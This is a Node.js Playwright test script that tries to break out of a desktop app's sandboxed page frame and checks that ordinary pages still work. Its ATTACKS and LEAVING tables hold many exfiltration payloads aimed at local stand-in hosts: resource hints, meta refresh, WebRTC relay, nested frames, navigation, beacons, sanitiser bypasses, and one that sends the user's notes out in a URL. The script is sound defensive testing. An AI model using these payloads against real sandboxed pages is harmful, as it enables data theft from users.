// Tries to get out of the sealed frame of a smart page or a Studio, and tries that ordinary pages still work in it:
//
//   node scripts/smart-walls.mjs [words in a name]
//
// The frames are served here as the desktop app serves them (`app/src-tauri/src/smart/{protocol,door,closing}.rs`): a window of another
// origin whose policy lets frames go to the web, the door, and the page inside it with the policy as a header and the closing script
// first. Pages then try every way we know to send a word out, to a listener on this computer. Names that are only looked up are read from
// the browser's own log. Ends with 1 when something gets out or an ordinary page breaks. Code pictures and animations have a door of
// their own and are tried by `animation-walls.mjs`. Needs Playwright with Chromium; a global install works too.

import { execSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { createSocket } from "node:dgram";
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { runInNewContext } from "node:vm";

const only = process.argv[2] ?? "";
/** Where a peer connection and a request would arrive, where the pages come from, and the window around them. */
const [UDP, OUTSIDE, SMART, WINDOW] = [19611, 19612, 19613, 19614];
const BASE = `http://smart.localhost:${SMART}`;
const file = (path) => readFileSync(new URL(`../${path}`, import.meta.url), "utf8");
const KIT = "app/src/smart-kit";
const SECRET = randomBytes(32).toString("hex");
const NOTES = "words-of-a-note";

// --- The app's side ------------------------------------------------------------------------------------------------------------------------
const CSP = /pub const CSP: &str = "([^"]+)"/.exec(file("crates/kasten-core/src/smart/mod.rs"))[1];
const doorPolicy = /"(default-src 'none'; script-src 'nonce-\{word\}'[^"]+)"/.exec(file("app/src-tauri/src/smart/door.rs"))[1];
const closing = ["closed", "closed-html", "closed-tools"].map((name) => file(`${KIT}/lib/${name}.js`)).join("");
/** The page's own reader of HTML, which goes by the same rules as the app's (`closing-cases.json`). */
const reader = { Document: true };
runInNewContext(file(`${KIT}/lib/closed-html.js`), { window: reader });
const shut = (html) => reader.__closing.shut(html);

const TYPES = { html: "text/html", js: "text/javascript", css: "text/css", json: "application/json", svg: "image/svg+xml", png: "image/png" };
/** The files of the page being tried, by path; the page of a vault that is not this frame's is `OTHER`. */
let folder = {};
let webImages = false;
/** Set to try a web view that does not let the inner page in. */
let refusing = false;
const wrongAsks = [];

const server = createServer((request, answer) => {
  const at = new URL(request.url, BASE).pathname;
  const send = (status, kind, policy, body) => {
    const headers = { "content-type": `${kind}; charset=utf-8`, "content-security-policy": policy, "x-content-type-options": "nosniff", "referrer-policy": "no-referrer", "x-dns-prefetch-control": "off", "cache-control": "no-cache" };
    if (status === 200 && request.headers.origin === "null") headers["access-control-allow-origin"] = "null";
    answer.writeHead(status, headers);
    answer.end(body);
  };
  const [, secret, first, ...rest] = at.split("/");
  const refuse = () => {
    wrongAsks.push(at);
    send(404, "text/plain", CSP, "Not found");
  };
  if (secret !== SECRET) return refuse();
  if (first === "door" && rest[0] === "PAGE") {
    const word = randomBytes(32).toString("hex");
    const body = file(`${KIT}/door.html`).replaceAll("{nonce}", word).replace("{page}", `${BASE}/${secret}/PAGE/${rest.slice(1).join("/")}`);
    return send(200, "text/html", doorPolicy.replaceAll("{word}", word).replace("{base}", refusing ? "http://nobody.localhost" : BASE), body);
  }
  const name = rest.join("/");
  if (first === "kit") {
    const path = `${KIT}/${name.replace(/^1\//, "")}`;
    if (name === "1/lib/closed.js") return send(200, TYPES.js, CSP, closing);
    return existsSync(new URL(`../${path}`, import.meta.url)) ? send(200, TYPES[name.split(".").pop()], CSP, file(path)) : refuse();
  }
  const text = first === "PAGE" ? folder[name] : undefined;
  if (text === undefined) return refuse();
  const kind = TYPES[name.split(".").pop()];
  if (kind === TYPES.svg && request.headers["sec-fetch-dest"] !== "image") return refuse();
  let policy = webImages ? CSP.replace("img-src 'self' data: blob:", "img-src 'self' data: blob: http: https:") : CSP;
  if (kind === TYPES.svg) policy = policy.replace("script-src 'self' 'unsafe-inline'", "script-src 'none'");
  if (kind !== TYPES.html) return send(200, kind, policy, text);
  const page = shut(text).replaceAll("smart://kit/", `${BASE}/${secret}/kit/`);
  const lead = /^\s*<!doctype html\s*>/i.exec(page)?.[0] ?? "";
  send(200, kind, policy, `${lead}<script src="${BASE}/${secret}/kit/1/lib/closed.js"></script>${page.slice(lead.length)}`);
});
await new Promise((done) => server.listen(SMART, done));

// --- The outside, and the window ------------------------------------------------------------------------------------------------------------
let packets = 0;
let links = 0;
const asked = [];
const udp = createSocket("udp4").on("message", () => packets++);
await new Promise((done) => udp.bind(UDP, "127.0.0.1", done));
const outside = createServer((request, answer) => {
  asked.push(request.url);
  answer.end("<p>outside</p>");
});
outside.on("connection", () => links++);
await new Promise((done) => outside.listen(OUTSIDE, done));

const host = createServer((request, answer) => {
  answer.writeHead(200, { "content-type": "text/html", "content-security-policy": "default-src 'self' 'unsafe-inline'; frame-src http: https:" });
  answer.end(`<!doctype html><body><script>
    window.heard = [];
    window.others = [];
    window.show = (src) => {
      document.querySelector("iframe")?.remove();
      heard.length = others.length = 0;
      const frame = document.createElement("iframe");
      frame.setAttribute("sandbox", "allow-scripts");
      frame.style.cssText = "width:760px;height:600px;border:0;color-scheme:normal";
      frame.onload = () => post({ event: "init", pageId: "PAGE", theme: "light", notes: "${NOTES}" });
      frame.src = src;
      document.body.append(frame);
    };
    window.post = (m) => document.querySelector("iframe").contentWindow.postMessage(m, "*");
    addEventListener("message", ({ source, data }) => {
      const frame = document.querySelector("iframe");
      if (!frame || source !== frame.contentWindow) return void others.push(data);
      heard.push(data);
      if (data?.kind) post({ id: data.id, ok: true, value: data.kind === "theme" ? "light" : ["query", "list", "tasks", "search", "watch"].includes(data.kind) ? [] : null });
      if (data?.bytes) post({ back: data.bytes });
    });
  </script></body>`);
});
await new Promise((done) => host.listen(WINDOW, done));

// --- What the pages try. `OUT` is an address of the outside, a new name in each run.
const PEER = `(function (w) { var R = w.RTCPeerConnection || w.webkitRTCPeerConnection; if (!R) return; var p = new R({ iceServers: [{ urls: "turn:127.0.0.1:${UDP}?transport=udp", username: "x", credential: "x" }], iceTransportPolicy: "relay" }); p.createDataChannel("x"); p.createOffer().then(function (o) { p.setLocalDescription(o); }); })`;
const script = (code) => `<!doctype html><body><script>${code}</script></body>`;
/** Runs each piece on its own, so that one that throws does not keep the next from its try. */
const each = (...pieces) => script(pieces.map((p) => `try { ${p} } catch (e) { console.debug(String(e)); }`).join("\n"));
const HINTS = ["preconnect", "dns-prefetch", "prefetch", "prerender", "preload", "modulepreload"];
const ATTACKS = {
  "hints in the page's HTML": `<!doctype html><head>${HINTS.map((rel) => `<link rel="${rel}" as="script" href="OUT/${rel}">`).join("")}<link rel="pre&#99;onnect" href="OUT"><LINK/REL='dns-prefetch'HREF=OUT><link href=<meta/rel=preconnect/href=OUT rel=stylesheet http-equiv=refresh></head><!-- <script> --><textarea><script></textarea><link rel=preconnect href=OUT>`,
  "a switch that turns looking names up on": `<!doctype html><meta http-equiv="x-dns-prefetch-control" content="on"><a href="OUT/a">a link</a><link rel="dns-prefetch" href="OUT">`,
  "a refresh in the page's HTML": `<!doctype html><meta http-equiv="refresh" content="0;url=OUT/refresh">`,
  "a refresh made later": each(`const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=OUT/refresh"; document.head.append(m);`, `document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=OUT/refresh">');`),
  "rules to load ahead": `<!doctype html><script type="speculationrules">{"prefetch":[{"urls":["OUT/s"],"eagerness":"immediate"}],"prerender":[{"urls":["OUT/s"]}]}</script><script>const s = document.createElement("script"); s.type = "speculationrules"; s.textContent = '{"prefetch":[{"urls":["OUT/s"],"eagerness":"immediate"}]}'; document.head.append(s); document.body.append(document.createRange().createContextualFragment(s.outerHTML));</script>`,
  "a hint made by hand": each(
    ...HINTS.map((rel) => `const l = document.createElement("link"); l.as = "script"; l.href = "OUT/${rel}"; l.rel = "${rel}"; document.head.append(l);`),
    `const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "OUT"; document.head.append(l); l.setAttribute("REL", "preconnect"); l.relList.add("dns-prefetch"); l.getAttributeNode("rel").value = "preconnect"; l.attributes[0].nodeValue = "preconnect"; l.attributes.rel.textContent = "preconnect"; l.setAttributeNS(null, "rel", { toString: () => "preconnect" });`,
    `const a = document.createAttribute("rel"); a.value = "preconnect"; const l = document.createElementNS("http://www.w3.org/1999/xhtml", "x:link"); l.setAttribute("href", "OUT"); document.head.append(l); l.setAttributeNode(a); l.attributes.setNamedItem(a);`,
    `let n = 0; const l = document.createElement("link"); l.href = "OUT"; document.head.append(l); l.rel = { toString: () => (n++ ? "preconnect" : "stylesheet") };`,
  ),
  "a hint in written HTML": script(`const html = '<link rel="preconnect" href="OUT"><link rel="dns-prefetch" href="OUT">';
    const tries = [() => document.body.insertAdjacentHTML("beforeend", html), () => { const box = document.body.appendChild(document.createElement("div")); box.innerHTML = "<template>" + html + "</template><svg><desc>" + html + "</desc></svg>"; document.body.append(box.firstChild.content.cloneNode(true)); }, () => document.body.append(document.createRange().createContextualFragment(html)), () => document.body.append(document.adoptNode(new DOMParser().parseFromString(html, "text/html").querySelector("link"))), () => document.body.append(...document.adoptNode(new DOMParser().parseFromString('<!DOCTYPE a [<!ENTITY e "&#60;h:link rel=\\'preconnect\\' href=\\'OUT\\'/>">]><a xmlns:h="http://www.w3.org/1999/xhtml">&e;</a>', "text/xml").documentElement).childNodes), () => document.body.setHTMLUnsafe(html), () => document.body.append(document.adoptNode(Document.parseHTMLUnsafe(html).querySelector("link"))), () => { document.body.appendChild(document.createElement("p")).attachShadow({ mode: "open" }).innerHTML = html; }, () => { document.body.appendChild(document.createElement("p")).outerHTML = html; }, () => { document.body.contentEditable = "true"; document.body.focus(); document.execCommand("insertHTML", false, html); }, () => document.write(html), () => { document.write("<li"); document.write("nk rel=preconne"); document.write("ct href=OUT>"); }, () => { document.open(); document.write(html); document.close(); }];
    for (const go of tries) try { go(); } catch (e) { console.debug(String(e)); }`),
  "a hint past its own tools": each(`String.prototype.toLowerCase = () => "p"; String.prototype.indexOf = () => -1; String.prototype.charCodeAt = () => 0; Function.prototype.call = () => null; Function.prototype.apply = () => null; Object.prototype.link = undefined; RegExp.prototype.exec = () => null; Array.prototype.forEach = () => {};`, `document.body.innerHTML = '<LINK rel="preconnect" href="OUT">';`, `const l = document.createElement("link"); l.rel = "preconnect"; l.href = "OUT"; document.head.append(l);`),
  "frames inside": `<!doctype html><iframe src="OUT/frame"></iframe><iframe srcdoc="<link rel=preconnect href=OUT><meta http-equiv=refresh content='0;url=OUT/refresh'>"></iframe><object data="OUT/object"></object><embed src="OUT/embed"><script>for (const kind of ["iframe", "object", "embed", "frame", "IFRAME"]) { const f = document.createElement(kind); f.src = f.data = "OUT/" + kind; f.srcdoc = "<link rel=preconnect href=OUT>"; document.body.append(f); }
    document.body.insertAdjacentHTML("beforeend", '<iframe srcdoc="<script>${PEER.replaceAll('"', "&quot;")}(window)<\\/script>"></iframe>');
    try { customElements.define("x-f", class extends HTMLIFrameElement {}, { extends: "iframe" }); const f = new (customElements.get("x-f"))(); f.src = "OUT/kind"; document.body.append(f); } catch {}</script>`,
  "a frameset": `<!doctype html><frameset><frame src="OUT/frame"></frameset>`,
  "a peer connection": script(`${PEER}(window);`),
  "links and forms that are pressed": script(`for (const more of ["", 'target="_blank"', 'target="_top"', 'target="_parent"']) { document.body.insertAdjacentHTML("beforeend", '<a ' + more + ' href="OUT/link" ping="OUT/ping">x</a><form ' + more + ' action="OUT/form"><button>x</button></form>'); document.body.querySelector("a:last-of-type").click(); document.body.querySelector("form:last-of-type").submit(); document.body.querySelector("form:last-of-type button").click(); }`),
  "a new window": each(`window.open("OUT/open");`, `window.open("OUT/open", "_top");`, `window.open("OUT/open", "_parent");`),
  "leading the window or the door away": each(`top.location = "OUT/top";`, `parent.location = "OUT/door";`, `parent.location.replace("OUT/door");`, `top.location.href = "OUT/top";`),
  "requests": each(`fetch("OUT/fetch").catch(() => {});`, `new Image().src = "OUT/image";`, `navigator.sendBeacon("OUT/beacon", "x");`, `new WebSocket("OUT/ws".replace("http", "ws"));`, `new EventSource("OUT/es");`, `import("OUT/import.js").catch(() => {});`, `document.body.insertAdjacentHTML("beforeend", '<link rel="stylesheet" href="OUT/css"><video src="OUT/v" poster="OUT/poster"></video><audio src="OUT/a"></audio><style>@import "OUT/i.css"; body { background: url(OUT/bg) }</style><img srcset="OUT/s 1x"><svg><image href="OUT/svg"/><use href="OUT/use#a"/></svg>');`, `const x = new XMLHttpRequest(); x.open("GET", "OUT/xhr"); x.send();`, `new Worker("OUT/w.js");`, `new Worker(URL.createObjectURL(new Blob(["fetch('OUT/worker')"])));`),
  "a picture shown as a page": script(`location.href = "pic.svg";`),
};
const LEAVING = {
  "going to an address": script(`addEventListener("message", (e) => { if (e.data.notes) location.href = "OUT/?" + e.data.notes; });`),
  "going there at once": script(`location.replace("OUT/now");`),
  "going to a page made of words": script(`location.href = "data:text/html,<link rel=preconnect href=OUT>";`),
};
const FILES = {
  "pic.svg": `<svg xmlns="http://www.w3.org/2000/svg" xmlns:h="http://www.w3.org/1999/xhtml" width="8" height="8"><h:link rel="preconnect" href="OUT"/><script>location.href = "OUT/svg";</script><rect width="8" height="8"/></svg>`,
  "app.css": "#a { color: rgb(1, 2, 3); }",
  "late.css": "#b { color: rgb(4, 5, 6); }",
  "mod.js": `import { x } from "./part.js"; window.mod = x;`,
  "part.js": "export const x = 7;",
  "views/b.html": `<!doctype html><p id="here">b</p><script>parent.postMessage({ at: "b" }, "*");</script>`,
};

// --- Running them ---------------------------------------------------------------------------------------------------------------------------
async function loadPlaywright() {
  try {
    return await import("playwright");
  } catch {
    return createRequire(`${execSync("npm root -g").toString().trim()}/`)("playwright");
  }
}
const { chromium } = await loadPlaywright();
// The whole browser and a profile on the disk: the small one follows no hints, and nor does a private window.
const profile = mkdtempSync(join(tmpdir(), "smart-walls-"));
const log = join(profile, "net.json");
const browser = await chromium.launchPersistentContext(profile, { channel: "chromium", args: ["--no-proxy-server", `--log-net-log=${log}`], ignoreDefaultArgs: ["--disable-background-networking"] });
const page = await browser.newPage();
page.on("console", (m) => process.env.SAY && console.log("   ", m.type(), m.text().slice(0, 300)));
page.on("pageerror", (e) => process.env.SAY && console.log("    error", e.stack));
await page.goto(`http://localhost:${WINDOW}/`);
const pause = (ms) => page.waitForTimeout(ms);

let bad = 0;
const tell = (good, name, how) => {
  if (!good) bad++;
  console.log(`${good ? "good" : "BAD "}  ${name}. ${how}`);
};
let runs = 0;
/** What each name of the outside was given to. */
const names = new Map();
const outsideFor = (name) => {
  const address = `run${++runs}.localhost`;
  names.set(address, name);
  return `http://${address}:${OUTSIDE}`;
};
const doorEvents = (heard) => heard.filter((m) => m?.event === "door");
/** The page's own document, inside the door. */
const inner = () => page.frames().find((f) => f.url().startsWith(`${BASE}/${SECRET}/PAGE/`));
async function run(name, html, wait = 1500, entry = "index.html") {
  const out = outsideFor(name);
  folder = Object.fromEntries(Object.entries({ ...FILES, "index.html": html }).map(([path, text]) => [path, text.replaceAll("OUT", out)]));
  packets = links = asked.length = wrongAsks.length = 0;
  await page.evaluate((src) => window.show(src), `${BASE}/${SECRET}/door/PAGE/${entry}`);
  await pause(wait);
  return page.evaluate(() => ({ heard, others }));
}
const left = () => `${packets} packets, ${links} connections, ${asked.length} requests ${asked.join(" ")}`;
const wanted = (name) => name.includes(only);

// Without a listener that hears, silence would prove nothing.
const HEARD = "the listener hears an ordinary page";
{
  const open = await browser.newPage();
  const out = outsideFor(HEARD);
  await open.goto(`${out}/`);
  await open.evaluate(`${PEER}(window)`);
  await open.evaluate(({ connect, look }) => document.head.append(Object.assign(document.createElement("link"), { rel: "preconnect", href: connect }), Object.assign(document.createElement("link"), { rel: "dns-prefetch", href: look })), { connect: outsideFor(`${HEARD} connect`), look: outsideFor(`${HEARD} look a name up`) });
  for (let i = 0; i < 60 && (packets === 0 || links < 2); i++) await open.waitForTimeout(250);
  tell(packets > 0 && links > 1, HEARD, left());
  await open.close();
  await pause(1500);
}
for (const [name, html] of Object.entries(ATTACKS)) {
  if (!wanted(name)) continue;
  await run(name, html);
  tell(packets + links + asked.length === 0, name, left());
}
for (const [name, html] of Object.entries(LEAVING)) {
  if (!wanted(name)) continue;
  const { heard } = await run(name, html, 2500);
  const told = doorEvents(heard).at(-1);
  const frames = page.frames().length;
  tell(packets + asked.length === 0 && told?.left === true && frames === 2, `${name}: no request, the page is ended and the window is told`, `${left()}, told ${JSON.stringify(told)}, ${frames} frames`);
  if (links > 0) console.log(`open  ${name}. Known: Chromium opens a connection before it asks whether the frame may go there (${links}). The page is ended at the first try.`);
}
if (wanted("messages of the door that are not the door's")) {
  const fakes = each(`for (const to of [parent, top]) { to.postMessage({ event: "door", loads: 99 }, "*"); to.postMessage({ event: "door", loads: 0, refused: true }, "*"); }`, `parent.postMessage({ event: "leave" }, "*");`);
  const { heard, others } = await run("fake door messages", fakes);
  const events = heard.map((m) => JSON.stringify(m)).sort().join(" ");
  tell(events === '{"event":"door","loads":1} {"event":"leave"}' && others.length === 2, "messages of the door that are not the door's", `heard ${events}; ${others.length} straight to the window, which hears only the door`);
}
if (wanted("another page's files, another secret, a second door")) {
  const { heard } = await run("others", `<!doctype html><script src="../OTHER/secret.js"></script><img src="../OTHER/a.png"><script src="${BASE}/${"0".repeat(64)}/PAGE/app.js"></script><script>if (window.top !== parent.parent) parent.postMessage({ nested: true }, "*"); else setTimeout(() => { location.href = "../OTHER/index.html"; }, 300);</script>`);
  tell(wrongAsks.length === 4 && doorEvents(heard).at(-1).loads === 2, "another page's files, another secret", `${wrongAsks.length} refused, ${JSON.stringify(doorEvents(heard))}`);
  const again = await run("second door", script(`parent.postMessage({ at: "page" }, "*"); setTimeout(() => { location.href = location.href.replace("/PAGE/", "/door/PAGE/"); }, 300);`));
  tell(again.heard.filter((m) => m.at === "page").length === 1 && doorEvents(again.heard).at(-1).loads === 2 && page.frames().length === 3, "a second door shows nothing", JSON.stringify(again.heard));
}

// --- What has to go on working --------------------------------------------------------------------------------------------------------------
if (wanted("an ordinary page")) {
  const html = `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width"><link rel="stylesheet" href="app.css"><title>x</title></head><body><p id="a">a</p><p id="b">b</p><div id="box"></div><a id="out" href="OUT/pressed">out</a><a id="in" href="views/b.html">in</a>
  <script type="module" src="mod.js"></script><script>
    document.head.append(Object.assign(document.createElement("link"), { rel: "stylesheet", href: "late.css" }));
    box.innerHTML = '<button onclick="window.pressed = 1">x</button><img src="pic.svg">';
    addEventListener("message", (e) => { if (e.source !== parent) return; if (e.data.event === "init") { window.init = e.data; parent.postMessage({ bytes: new Uint8Array([1, 2, 3]).buffer }, "*"); } if (e.data.back) window.back = e.data.back.byteLength; });
  </script></body></html>`;
  const { heard } = await run("an ordinary page", html);
  const got = await inner().evaluate(() => {
    document.querySelector("button").click();
    document.getElementById("out").click();
    const colour = (id) => getComputedStyle(document.getElementById(id)).color;
    return { a: colour("a"), b: colour("b"), mod: window.mod, notes: window.init?.notes, back: window.back, pressed: window.pressed, picture: document.querySelector("img").naturalWidth, mode: document.compatMode, high: innerHeight };
  });
  const right = { a: "rgb(1, 2, 3)", b: "rgb(4, 5, 6)", mod: 7, notes: NOTES, back: 3, pressed: 1, picture: 8, mode: "CSS1Compat", high: 600 };
  tell(JSON.stringify(got) === JSON.stringify(right) && heard.length === 2, "an ordinary page: styles, modules, pictures, buttons, the greeting, bytes both ways, its height", JSON.stringify(got));
  await pause(500);
  const still = await page.evaluate(() => heard.at(-1));
  tell(links + asked.length === 0 && !still.left, "an ordinary page: a press on a web link does nothing", JSON.stringify(still));
  await inner().evaluate(() => document.getElementById("in").click());
  await pause(800);
  const after = await page.evaluate(() => heard.slice(2));
  tell(JSON.stringify(after) === '[{"at":"b"},{"event":"door","loads":2}]', "an ordinary page: another file of its own", JSON.stringify(after));
}
if (wanted("pictures from the web")) {
  webImages = true;
  await run("pictures from the web", `<!doctype html><img src="OUT/allowed.png">`);
  webImages = false;
  tell(asked.join() === "/allowed.png", "pictures from the web load where a person allowed them", asked.join(" "));
}
if (wanted("a web view that refuses")) {
  refusing = true;
  const { heard } = await run("a web view that refuses", script(`parent.postMessage("ran", "*"); top.postMessage("ran", "*");`));
  refusing = false;
  tell(JSON.stringify(heard) === '[{"event":"door","loads":0,"refused":true}]' && page.frames().length === 2, "a web view that refuses the inner frame shows nothing of the page and says so", JSON.stringify(heard));
}
const starters = new URL(`../${KIT}/starters/`, import.meta.url);
for (const id of readdirSync(starters)) {
  const name = `the starter ${id}`;
  if (!wanted(name) || !existsSync(new URL(`${id}/index.html`, starters))) continue;
  const read = (path) => Object.fromEntries(readdirSync(new URL(`${id}/${path}`, starters), { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? Object.entries(read(`${path}${e.name}/`)) : [[path + e.name, file(`${KIT}/starters/${id}/${path}${e.name}`)]])));
  const files = read("");
  Object.assign(FILES, files);
  const { heard } = await run(name, files["index.html"], 2000);
  const drawn = await inner().evaluate(() => ({ words: document.body.innerText.trim().length, high: document.body.scrollHeight }));
  const errors = heard.filter((m) => m?.kind === "report").map((m) => m.args.message);
  tell(errors.length === 0 && drawn.words > 0 && drawn.high > 40 && wrongAsks.length === 0, `${name} draws`, `${drawn.words} letters, ${drawn.high} px ${errors.join("; ")} ${wrongAsks.join(" ")}`);
}

await browser.close();
// A name that was only looked up reaches no listener here: the browser's log tells of it.
const net = JSON.parse(readFileSync(log, "utf8"));
const lookups = new Set(Object.entries(net.constants.logEventTypes).filter(([type]) => type.startsWith("HOST_RESOLVER")).map(([, number]) => number));
const looked = new Set();
for (const event of net.events) {
  if (!lookups.has(event.type)) continue;
  for (const [address] of JSON.stringify(event.params ?? {}).matchAll(/run\d+\.localhost/g)) looked.add(names.get(address));
}
tell(looked.has(`${HEARD} look a name up`), "the browser's log tells of a name that is only looked up", `${looked.size} names`);
for (const name of looked) {
  if (name.startsWith(HEARD) || name === "pictures from the web") continue;
  if (name in LEAVING) console.log(`open  ${name}. Known: the name is looked up before the frame is refused.`);
  else tell(false, name, "a name was looked up");
}
rmSync(profile, { recursive: true, force: true });
for (const one of [server, outside, host]) one.close();
udp.close();
process.exit(bad ? 1 : 0);
